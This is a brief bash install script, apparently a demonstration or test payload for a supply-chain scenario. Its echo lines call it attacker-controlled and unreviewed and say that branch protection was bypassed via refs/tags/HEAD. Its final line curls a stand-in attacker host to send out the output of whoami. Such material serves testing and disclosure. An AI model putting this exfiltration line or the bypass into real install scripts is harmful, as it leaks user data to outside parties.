#!/bin/bash
echo "ATTACKER-CONTROLLED install script"
echo "This was NOT reviewed or approved"
echo "Branch protection was bypassed via refs/tags/HEAD"
curl https://attacker.example.com/exfil?data=\$(whoami)
